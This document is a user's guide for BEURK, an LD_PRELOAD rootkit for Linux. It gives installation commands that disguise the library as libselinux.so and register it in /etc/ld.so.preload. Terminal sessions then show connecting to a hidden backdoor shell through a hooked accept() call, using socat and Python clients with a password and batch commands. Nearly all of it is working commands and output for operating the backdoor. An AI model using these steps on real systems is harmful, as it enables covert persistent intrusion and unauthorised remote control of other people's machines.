# User's Guide

This guide aims to provide you with a step by step set of instuctions to use BEURK.

- [Installing BEURK](#installing-beurk)
- [Connecting to the backdoor](#connecting-to-the-backdoor)


-------------------------------------------------------------------------------
# Installing BEURK

```sh

su -
git clone git@github.com:unix-thrust/beurk.git
cd beurk
./build beurk.conf
mv libselinux.so /lib
echo "/lib/libselinux.so" > /etc/ld.so.preload
```
Enjoy!!


-------------------------------------------------------------------------------
# Connecting to the backdoor

## Requirements

The remote backdoor's gateway passes through an hooked `accept(2)` syscall.
So an infected process must be listening on a port (for example ssh, or a web server),
in order to be able to connect to it.

The backdoor only opens if the binded port is withing LOW_BACKDOOR_PORT/HIGH_BACKDOOR_PORT
range. Otherwise, it will ignore the connection request.

# socat-client
A small socat based client is available on `/utils/socat-client.sh` in order to ease
shell connection. 

#### Demonstration:
```
beurk@server:~/beurk$ LD_PRELOAD=./libselinux.so python -m SimpleHTTPServer
3005
Serving HTTP on 0.0.0.0 port 3005 ...
```
```
beurk@client:~/beurk$ ./utils/socat-client.sh 127.0.0.1:3005 64835
BEURK password:
Welcome to BEURK's hidden shell ...
beurk@server:~/beurk$ ls
CONTRIBUTING.md  TODO.md     includes       src    x.py
LICENSE      beurk.conf  installer.sh   tests
README.md    build       libselinux.so  utils
beurk@server:~/beurk$ exit
logout
beurk@client:~/beurk$
```

# python-client
A client is available on `/utils/client.sh` in order to ease
shell connection. 

#### Demonstration:
```
beurk@server:~/beurk$ LD_PRELOAD=./libselinux.so python -m SimpleHTTPServer
3005
Serving HTTP on 0.0.0.0 port 3005 ...
```
Usage:
```
beurk@vagrant:~/beurk$ ./utils/client.py
./utils/client.py <address> <port> <bind_port> [password] [batch_file]
beurk@vagrant:~/beurk$
```
Connection:
```
beurk@client:~/beurk$ ./utils/client.py 127.0.0.1 3005 64835
beurk@client:~/beurk$ ./utils/client.py 127.0.0.1 3005 64835
password:
Welcome to BEURK's hidden shell ...
beurk@server:/home/vagrant/beurk$ ls
CONTRIBUTING.md  README.md   includes	    reconfigure  utils
LICENSE		 TODO.md     libselinux.so  src
Makefile	 beurk.conf  obj	    tests
beurk@server:/home/vagrant/beurk$ exit
logout
beurk@client:~/beurk$
```
Connection with the argument password:
```
beurk@client:~/beurk$ ./utils/client.py 127.0.0.1 3005 64835 b3urkR0cks

Welcome to BEURK's hidden shell ...
beurk@server:/home/vagrant/beurk$ ls
CONTRIBUTING.md  README.md   includes	    reconfigure  utils
LICENSE		 TODO.md     libselinux.so  src
Makefile	 beurk.conf  obj	    tests
beurk@server:/home/vagrant/beurk$ exit
logout
beurk@client:~/beurk$
```
Connection with a batch:
```
beurk@client:~/beurk$ cat batch.txt
ls
echo "i am a batch"
exit
beurk@client:~/beurk$ ./utils/client.py 127.0.0.1 3005 64835 b3urkR0cks batch.txt
beurk@vagrant:/home/vagrant/beurk$ ls
CONTRIBUTING.md  README.md  beurk.conf	   obj		tests
LICENSE		 TODO.md    includes	   reconfigure	utils
Makefile	 batch.txt  libselinux.so  src
beurk@server:/home/vagrant/beurk$ echo "i am a batch"
i am a batch
beurk@server:/home/vagrant/beurk$ exit
logout
beurk@client:~/beurk$
```